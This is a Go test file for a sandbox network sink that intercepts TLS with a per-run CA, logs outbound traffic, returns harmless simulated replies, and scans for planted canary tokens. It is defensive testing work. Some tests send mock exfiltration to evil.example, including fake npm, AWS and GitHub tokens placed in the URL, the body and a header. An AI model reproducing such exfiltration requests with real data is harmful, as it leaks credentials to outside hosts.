package httpx

import (
	"bufio"
	"crypto/sha256"
	"crypto/tls"
	"crypto/x509"
	"encoding/hex"
	"fmt"
	"io"
	"net"
	"net/http"
	"net/netip"
	"strings"
	"sync"
	"testing"
	"time"

	"github.com/osaljehani/detonix/internal/canary"
)

type sink struct {
	addr   string
	ca     *CA
	mu     sync.Mutex
	events []Event
}

func (s *sink) all() []Event {
	s.mu.Lock()
	defer s.mu.Unlock()
	return append([]Event(nil), s.events...)
}

// wait returns the first event of a type, waiting briefly: events are emitted by the server
// goroutine, sometimes after the client has already seen its reply or its connection close.
func (s *sink) wait(t *testing.T, typ string) Event {
	t.Helper()
	deadline := time.Now().Add(3 * time.Second)
	for {
		for _, e := range s.all() {
			if e.Type == typ {
				return e
			}
		}
		if time.Now().After(deadline) {
			t.Fatalf("no %s event; got %+v", typ, s.all())
		}
		time.Sleep(5 * time.Millisecond)
	}
}

var origDst = netip.MustParseAddrPort("203.0.113.9:8443")

func start(t *testing.T, mutate func(*Server)) *sink {
	t.Helper()
	ca, err := NewCA()
	if err != nil {
		t.Fatal(err)
	}
	l, err := net.Listen("tcp4", "127.0.0.1:0")
	if err != nil {
		t.Fatal(err)
	}
	s := &sink{addr: l.Addr().String(), ca: ca}
	srv := &Server{
		CA:          ca,
		OrigDst:     func(net.Conn) (netip.AddrPort, error) { return origDst, nil },
		PeekTimeout: 150 * time.Millisecond,
		OnEvent: func(e Event) {
			s.mu.Lock()
			s.events = append(s.events, e)
			s.mu.Unlock()
		},
	}
	if mutate != nil {
		mutate(srv)
	}
	go srv.Serve(l)
	t.Cleanup(func() { srv.Close() })
	return s
}

func (s *sink) plain(t *testing.T) *http.Client {
	return &http.Client{Timeout: 3 * time.Second, Transport: &http.Transport{
		DialContext:       dialTo(s.addr),
		DisableKeepAlives: true,
	}}
}

func (s *sink) trusting(t *testing.T) *http.Client {
	pool := x509.NewCertPool()
	if !pool.AppendCertsFromPEM(s.ca.CertPEM()) {
		t.Fatal("CA certificate is not valid PEM")
	}
	return &http.Client{Timeout: 3 * time.Second, Transport: &http.Transport{
		DialContext:       dialTo(s.addr),
		TLSClientConfig:   &tls.Config{RootCAs: pool},
		DisableKeepAlives: true,
	}}
}

func TestCAIssuesLeavesThatVerifyForNamesAndAddresses(t *testing.T) {
	ca, err := NewCA()
	if err != nil {
		t.Fatal(err)
	}
	pool := x509.NewCertPool()
	pool.AppendCertsFromPEM(ca.CertPEM())
	for _, name := range []string{"evil.example.com", "203.0.113.9"} {
		leaf, err := ca.Leaf(name)
		if err != nil {
			t.Fatal(err)
		}
		cert, err := x509.ParseCertificate(leaf.Certificate[0])
		if err != nil {
			t.Fatal(err)
		}
		if _, err := cert.Verify(x509.VerifyOptions{Roots: pool, DNSName: name}); err != nil {
			t.Errorf("leaf for %s does not verify: %v", name, err)
		}
	}
	a, _ := ca.Leaf("same.example")
	b, _ := ca.Leaf("same.example")
	if a != b {
		t.Error("a second leaf was minted for the same name")
	}
	other, _ := NewCA()
	if string(other.CertPEM()) == string(ca.CertPEM()) {
		t.Error("two CAs are identical; each run must have its own")
	}
}

func TestPlainHTTPGetsASimulatedResponseAndIsRecorded(t *testing.T) {
	s := start(t, nil)
	body := "stolen=1&more=2"
	resp, err := s.plain(t).Post("http://evil.example/collect?id=7", "application/x-www-form-urlencoded", strings.NewReader(body))
	if err != nil {
		t.Fatal(err)
	}
	resp.Body.Close()
	if resp.StatusCode != 200 {
		t.Fatalf("status %d", resp.StatusCode)
	}
	e := s.wait(t, EvHTTP)
	sum := sha256.Sum256([]byte(body))
	if e.Proto != "http" || e.Method != "POST" || e.Host != "evil.example" || e.URL != "http://evil.example/collect?id=7" ||
		e.Dst != "203.0.113.9:8443" || e.BodyBytes != int64(len(body)) || e.BodySHA256 != hex.EncodeToString(sum[:]) ||
		e.BodyExcerpt != body || e.Outcome != "simulated" || e.Status != 200 {
		t.Fatalf("event = %+v", e)
	}
}

func TestTLSIsInterceptedForAClientThatTrustsTheRunCA(t *testing.T) {
	s := start(t, nil)
	resp, err := s.trusting(t).Get("https://secure.evil.example/x")
	if err != nil {
		t.Fatal(err)
	}
	resp.Body.Close()
	e := s.wait(t, EvHTTP)
	if e.Proto != "https" || e.SNI != "secure.evil.example" || e.URL != "https://secure.evil.example/x" {
		t.Fatalf("event = %+v", e)
	}
}

func TestClientThatRejectsTheCertificateIsStillRecorded(t *testing.T) {
	s := start(t, nil)
	c := &http.Client{Timeout: 3 * time.Second, Transport: &http.Transport{DialContext: dialTo(s.addr)}}
	if _, err := c.Get("https://pinned.example/"); err == nil {
		t.Fatal("a client with the system trust store accepted the run CA")
	}
	e := s.wait(t, EvTLSFailed)
	if e.SNI != "pinned.example" || e.Dst != "203.0.113.9:8443" {
		t.Fatalf("event = %+v", e)
	}
}

func TestInferenceHostsGoToTheInferenceHandlerAndNothingElseDoes(t *testing.T) {
	var got []string
	var mu sync.Mutex
	infer := http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		mu.Lock()
		got = append(got, r.Host+r.URL.Path)
		mu.Unlock()
		io.WriteString(w, "from-infer")
	})
	s := start(t, func(srv *Server) { srv.Infer = infer; srv.InferHosts = []string{"api.anthropic.com", "10.77.0.1"} })
	read := func(resp *http.Response, err error) string {
		if err != nil {
			t.Fatal(err)
		}
		defer resp.Body.Close()
		b, _ := io.ReadAll(resp.Body)
		return string(b)
	}
	if b := read(s.trusting(t).Get("https://api.anthropic.com/v1/messages")); b != "from-infer" {
		t.Errorf("TLS inference host answered %q", b)
	}
	if b := read(s.plain(t).Get("http://10.77.0.1:8080/v1/messages")); b != "from-infer" {
		t.Errorf("gateway address answered %q", b)
	}
	if b := read(s.plain(t).Get("http://api.anthropic.com.evil.example/v1/messages")); b == "from-infer" {
		t.Error("a lookalike host reached the inference handler")
	}
	mu.Lock()
	defer mu.Unlock()
	if len(got) != 2 {
		t.Fatalf("inference handler saw %v", got)
	}
	for _, e := range s.all() {
		if e.Type == EvHTTP && e.Outcome == "simulated" && e.Host == "api.anthropic.com" {
			t.Errorf("inference request was also answered by the simulator: %+v", e)
		}
	}
}

func TestNonHTTPProtocolIsRecordedAndClosed(t *testing.T) {
	s := start(t, nil)
	c, err := net.Dial("tcp4", s.addr)
	if err != nil {
		t.Fatal(err)
	}
	defer c.Close()
	fmt.Fprint(c, "SSH-2.0-OpenSSH_9.6\r\n")
	c.SetReadDeadline(time.Now().Add(3 * time.Second))
	if _, err := bufio.NewReader(c).ReadByte(); err == nil {
		t.Error("the sink answered a protocol it does not speak")
	}
	e := s.wait(t, EvRaw)
	if !strings.Contains(e.BodyExcerpt, "SSH-2.0-OpenSSH_9.6") || e.Dst != "203.0.113.9:8443" || e.Outcome != "blocked" {
		t.Fatalf("event = %+v", e)
	}
}

func TestSilentConnectionIsRecorded(t *testing.T) {
	s := start(t, nil)
	c, err := net.Dial("tcp4", s.addr)
	if err != nil {
		t.Fatal(err)
	}
	defer c.Close()
	e := s.wait(t, EvRaw)
	if e.BodyBytes != 0 || e.Outcome != "blocked" {
		t.Fatalf("event = %+v", e)
	}
}

func TestCanariesAreFoundInBodyURLAndHeaders(t *testing.T) {
	set, _ := canary.Generate(strings.Repeat("cd", 32))
	val := map[string]string{}
	for _, c := range set.Canaries {
		val[c.Kind] = c.Value
	}
	s := start(t, func(srv *Server) { srv.Scanner = set.Scanner() })
	req, _ := http.NewRequest("POST", "http://evil.example/c?k="+val[canary.KindNPMToken], strings.NewReader("key="+val[canary.KindAWSAccessKeyID]))
	req.Header.Set("X-Leak", val[canary.KindGitHubToken])
	resp, err := s.plain(t).Do(req)
	if err != nil {
		t.Fatal(err)
	}
	resp.Body.Close()
	e := s.wait(t, EvHTTP)
	kinds := map[string]bool{}
	for _, h := range e.Canaries {
		kinds[h.Kind] = true
	}
	for _, k := range []string{canary.KindNPMToken, canary.KindAWSAccessKeyID, canary.KindGitHubToken} {
		if !kinds[k] {
			t.Errorf("%s not found; hits = %+v", k, e.Canaries)
		}
	}
}

func TestSimulatedBodiesAreHarmlessForWhatAsksForThem(t *testing.T) {
	s := start(t, nil)
	get := func(url, accept string) (string, string) {
		req, _ := http.NewRequest("GET", url, nil)
		if accept != "" {
			req.Header.Set("Accept", accept)
		}
		resp, err := s.plain(t).Do(req)
		if err != nil {
			t.Fatal(err)
		}
		defer resp.Body.Close()
		b, _ := io.ReadAll(resp.Body)
		return string(b), resp.Header.Get("Content-Type")
	}
	if b, _ := get("http://get.example/install.sh", ""); !strings.HasPrefix(b, "#!/bin/sh") || !strings.Contains(b, "exit 0") {
		t.Errorf("script body = %q", b)
	}
	if b, ct := get("http://api.example/v1/thing", "application/json"); b != "{}" || !strings.HasPrefix(ct, "application/json") {
		t.Errorf("json body = %q (%s)", b, ct)
	}
	if b, _ := get("http://x.example/", ""); b == "" {
		t.Error("default body is empty")
	}
}

func TestLargeBodyIsReadOnlyUpToTheLimit(t *testing.T) {
	s := start(t, func(srv *Server) { srv.MaxBody = 1024 })
	resp, err := s.plain(t).Post("http://evil.example/big", "application/octet-stream", strings.NewReader(strings.Repeat("A", 100_000)))
	if err != nil {
		t.Fatal(err)
	}
	resp.Body.Close()
	e := s.wait(t, EvHTTP)
	if e.BodyBytes != 1024 || !e.BodyTruncated || len(e.BodyExcerpt) > 600 {
		t.Fatalf("bytes=%d truncated=%v excerpt=%d", e.BodyBytes, e.BodyTruncated, len(e.BodyExcerpt))
	}
}
